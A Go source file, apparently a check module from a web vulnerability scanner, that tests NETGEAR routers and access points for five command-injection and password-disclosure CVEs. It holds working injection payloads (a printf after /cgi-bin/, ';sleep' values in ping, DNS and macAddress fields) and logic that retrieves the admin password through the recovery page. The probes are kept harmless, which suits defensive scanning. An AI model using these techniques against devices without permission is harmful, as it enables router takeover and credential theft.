package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Netgear{}) }

const (
	ruleNetgearCGI   = "app.netgear.cve-2016-6277"
	ruleNetgearBoard = "app.netgear.cve-2016-1555"
	ruleNetgearAdmin = "app.netgear.cve-2017-5521"
	ruleNetgearPing  = "app.netgear.cve-2017-6077"
	ruleNetgearDNS   = "app.netgear.cve-2017-6334"
)

var (
	// netgearRealm is the sign-in of NETGEAR's routers, naming the model
	// (some leave it empty).
	netgearRealm = regexp.MustCompile(`(?i)Basic realm="NETGEAR ([^"]*)"`)
	// netgearID is the number the refused sign-in gives, and
	// netgearRecovered the password recovery's last page.
	netgearID        = regexp.MustCompile(`unauth\.cgi\?id=(\d+)`)
	netgearRecovered = regexp.MustCompile(`(?is)Router Admin Password\s*</td>\s*<td[^>]*>\s*[^<\s]`)
	// netgearDGN is the DGN2200's first page, signed in.
	netgearDGN   = regexp.MustCompile(`(?i)<META name="description" content="DGN2200`)
	netgearTitle = regexp.MustCompile(`(?i)<title>\s*NETGEAR[^<]*</title>`)
)

// netgearPrintf starts the probe of CVE-2016-6277. The command's output is
// the whole answer, so it prints a status line first. Only the last
// command's output comes back, and the path ends at a slash: one printf,
// with the slash and the spaces in octal.
const netgearPrintf = `/cgi-bin/;printf${IFS}HTTP\\0571.0\\040200\\040OK\\n\\n`

// Netgear checks NETGEAR's routers and access points for commands run
// before any sign-in:
//
//   - CVE-2016-6277 (R6250, R6400, R7000, R8000 and others): what follows
//     /cgi-bin/ in the path goes into a shell command, whose output is the
//     answer. The probe has it print the sum of two random numbers: the
//     sum shows a shell ran it (certain).
//   - CVE-2016-1555 (WN604, WNAP210v2, WNAP320, WNDAP350, WNDAP360 and
//     others): boardDataWW.php, a page for the factory, puts macAddress in
//     a command. The value needs 12 hex digits in it, but the command
//     writes a MAC address given alone to the device, and renames the
//     access point when it succeeds. So the probe's value starts with the
//     separator (nothing is written), sleeps, and fails; the digits are in
//     a shell comment. Timed.
//   - CVE-2017-5521 (R8500, R6400, R7000, R8000 and others): the last page
//     of the password recovery shows the admin password to whoever has the
//     number that a refused sign-in gives, without the questions before it.
//     The password isn't kept. Where the owner has turned recovery on, the
//     page asks the questions, and nothing is reported.
//   - CVE-2017-6077 and CVE-2017-6334 (DGN2200), when the scan is signed in
//     (its headers have the router's account): the diagnostics page's ping
//     and DNS lookup put the address and the name in a command. Timed.
//
// Validated on the DGN2200 1.0.0.50, the R7000 1.0.7.2, the WNAP320 2.0.3 and 3.0.5.0 (fixed),
// and the R8500 1.0.2.26 and 1.0.2.100 (fixed) in test/labs/firmware.
type Netgear struct{}

func (Netgear) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.netgear",
		Name: "NETGEAR router and access point command injection and password disclosure (CVE-2016-6277, CVE-2016-1555, CVE-2017-5521, CVE-2017-6077, CVE-2017-6334)",
		Description: "On NETGEAR routers, has a command after /cgi-bin/; print the sum of two random numbers. On its " +
			"access points, puts a sleep in the factory page's macAddress, timed, in a value that writes nothing to the device. " +
			"Asks routers for the last page of the password recovery, with the number a refused sign-in gives. " +
			"Signed in to a DGN2200, puts a sleep in the diagnostics page's ping and DNS lookup, timed.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "netgear", "device", "cmdi", "rce"},
		Rules:         []string{ruleNetgearCGI, ruleNetgearBoard, ruleNetgearAdmin, ruleNetgearPing, ruleNetgearDNS},
	}
}

func (Netgear) Run(ctx context.Context, env *engine.Env) error {
	model, router := pageHeader(env, "WWW-Authenticate", netgearRealm)
	titled, dgn := false, false
	for _, ex := range pages(env) {
		dgn = dgn || netgearDGN.Match(ex.Body)
		titled = titled || (isHTML(ex) && netgearTitle.Match(ex.Body))
	}
	if dgn {
		netgearDiagnostics(ctx, env)
	}
	if !router && !titled {
		return nil
	}
	if model != "" {
		model = "NETGEAR " + model
	}
	if router {
		netgearPassword(ctx, env)
	}
	netgearCGI(ctx, env, model)
	if titled {
		netgearBoard(ctx, env)
	}
	return nil
}

func netgearCGI(ctx context.Context, env *engine.Env, model string) {
	try := func() (path, sum string, ev *finding.Evidence) {
		prefix := "yw" + strings.ToLower(inject.Letters(4))
		x, y := inject.Number(100000, 499999), inject.Number(100000, 499999)
		path = netgearPrintf + prefix + "$((" + strconv.Itoa(x) + "+" + strconv.Itoa(y) + `))\\n`
		sum = prefix + strconv.Itoa(x+y)
		req, err := rawRequest(ctx, env, http.MethodGet, path, "")
		if err != nil {
			return path, sum, nil
		}
		ex, err := env.HTTP.Do(req)
		if err != nil || !bytes.Contains(ex.Body, []byte(sum)) {
			return path, sum, nil
		}
		e := ex.Evidence()
		return path, sum, &e
	}
	if _, _, ev := try(); ev == nil {
		return
	}
	path, sum, ev := try() // again, with other numbers
	if ev == nil {
		return
	}
	ev.Payload, ev.Highlight = path, sum
	ev.Data = map[string]string{"shown": "the command after /cgi-bin/; answered " + sum + ", the sum of the numbers in it, twice: a shell ran it"}
	if model != "" {
		ev.Data["model"] = model
	}
	env.Emit(finding.Finding{RuleID: ruleNetgearCGI, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: "/cgi-bin/"}).String(), Method: http.MethodGet,
			Parameter: "path", ParameterIn: "path"}, Evidence: *ev})
}

// netgearDiagnostics tests the DGN2200's diagnostics page: its ping of an
// address, and its lookup of a name, both the router's own.
func netgearDiagnostics(ctx context.Context, env *engine.Env) {
	for _, d := range []struct{ rule, page, param, value, what, button string }{
		{ruleNetgearPing, "/ping.cgi", "ping_IPAddr", "127.0.0.1", "the address to ping", "ping"},
		{ruleNetgearDNS, "/dnslookup.cgi", "host_name", "localhost", "the name to look up", "lookup"},
	} {
		value := func(secs int) string { return d.value + ";sleep " + strconv.Itoa(secs) + ";" }
		res, ex := sleptFor(ctx, env, func(ctx context.Context, secs int) (*http.Request, error) {
			req, err := rawRequest(ctx, env, http.MethodPost, d.page, url.Values{d.param: {value(secs)}, d.button: {"yes"}}.Encode())
			if err == nil {
				req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
			}
			return req, err
		})
		if res == nil {
			continue
		}
		emitSlept(env, d.rule, d.what, value(res.Seconds),
			finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: d.page}).String(), Method: http.MethodPost,
				Parameter: d.param, ParameterIn: "body"}, res, ex, map[string]string{"model": "NETGEAR DGN2200"})
	}
}

func netgearPassword(ctx context.Context, env *engine.Env) {
	// The number changes with each refusal, so another request in between
	// (the scan's own) spoils it.
	for range 3 {
		refused, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/"}).String())
		if err != nil {
			return
		}
		id := netgearID.FindSubmatch(refused.Body)
		if id == nil {
			return
		}
		u := env.Target.ResolveReference(&url.URL{Path: "/passwordrecovered.cgi", RawQuery: "id=" + string(id[1])}).String()
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, u, http.NoBody)
		if err != nil {
			return
		}
		ex, err := env.HTTP.Do(req)
		if err != nil || !netgearRecovered.Match(ex.Body) {
			continue
		}
		ev := ex.Evidence()
		if ev.Response != nil {
			ev.Response.Body = "" // the password: kept out of the report
		}
		ev.Data = map[string]string{"shown": "the password recovery's last page showed the router's admin password, with no sign-in and " +
			"no question asked (it isn't kept)"}
		env.Emit(finding.Finding{RuleID: ruleNetgearAdmin, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: "/passwordrecovered.cgi"}).String(), Method: http.MethodPost,
				Parameter: "id", ParameterIn: "query"}, Evidence: ev})
		return
	}
}

func netgearBoard(ctx context.Context, env *engine.Env) {
	for _, page := range []string{"/boardDataWW.php", "/boardDataNA.php"} {
		u := env.Target.ResolveReference(&url.URL{Path: page}).String()
		form, err := env.HTTP.Get(ctx, u)
		// Fixed, it's a redirect to the sign-in.
		if err != nil || form.Response.StatusCode != http.StatusOK || !bytes.Contains(form.Body, []byte(`name="macAddress"`)) {
			continue
		}
		mac := func(secs int) string { return ";sleep " + strconv.Itoa(secs) + ";false #112233445566" }
		res, ex := sleptFor(ctx, env, func(ctx context.Context, secs int) (*http.Request, error) {
			req, err := http.NewRequestWithContext(ctx, http.MethodPost, u, strings.NewReader(
				url.Values{"macAddress": {mac(secs)}, "reginfo": {"0"}, "writeData": {"Submit"}}.Encode()))
			if err != nil {
				return nil, err
			}
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
			return req, nil
		})
		if res != nil {
			emitSlept(env, ruleNetgearBoard, "the factory page's macAddress", mac(res.Seconds),
				finding.Location{URL: u, Method: http.MethodPost, Parameter: "macAddress", ParameterIn: "body"}, res, ex, nil)
			return
		}
	}
}
